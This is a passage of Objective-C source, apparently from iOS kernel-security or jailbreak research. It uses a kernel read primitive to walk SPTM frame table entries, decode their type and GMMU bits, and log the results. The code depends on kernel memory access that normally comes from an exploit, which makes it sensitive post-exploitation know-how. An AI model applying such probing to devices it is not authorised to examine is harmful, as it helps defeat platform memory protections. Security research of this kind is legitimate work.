            fteBase, entryCount, scanCount]);

        uint64_t seenKeys[64];
        NSUInteger seenCount = 0;
        uint64_t nonzeroEntries = 0, gmmuEntries = 0;
        for (uint64_t i = 0; i < scanCount; ++i) {
            uint64_t entry = 0;
            if (krw_kreadbuf(fteBase + i * 0x10, &entry, sizeof(entry)) !=
                KRWStatusOK) {
                SptmProbeLog([NSString stringWithFormat:
                    @"SPTM_PROBE FTE read failed index=%llu", i]);
                break;
            }
            if (entry != 0) ++nonzeroEntries;
            uint32_t refcount = (uint32_t)(entry & 0xffff);
            uint32_t type = (uint32_t)((entry >> 16) & 0xff);
            uint32_t uvar3 = (uint32_t)((entry >> 48) & 0xffff);
            if ((uvar3 & 0xc000) != 0) ++gmmuEntries;
            uint64_t key = ((uint64_t)type << 16) | uvar3;
            BOOL seen = NO;
            for (NSUInteger j = 0; j < seenCount; ++j) {
                if (seenKeys[j] == key) {
                    seen = YES;
                    break;
                }
            }
            if (!seen && entry != 0 && seenCount < 64) {
                seenKeys[seenCount++] = key;
                SptmProbeLog([NSString stringWithFormat:
                    @"SPTM_PROBE FTE i=%llu ref=0x%04x type=%u "
                    @"uvar3=0x%04x gmmu=%d entry=0x%016llx",
                    i, refcount, type, uvar3,
                    (int)((uvar3 & 0xc000) != 0), entry]);
            }
        }
        SptmProbeLog([NSString stringWithFormat:
            @"SPTM_PROBE FTE SUMMARY scanned=%llu nonzero=%llu gmmu=%llu",
            scanCount, nonzeroEntries, gmmuEntries]);
        return YES;
    } @finally {
        if (sessionOpen) {
            int endStatus = krw_kread_bulk_session_end();
            if (endStatus != KRWStatusOK) {
                SptmProbeLog([NSString stringWithFormat:
                    @"SPTM_PROBE SESSION end failed status=%d error=%@",
                    endStatus, krw_last_error()]);
            } else {
                SptmProbeLog(@"SPTM_PROBE SESSION end ok");
            }
        }
        [lock unlock];
    }
}
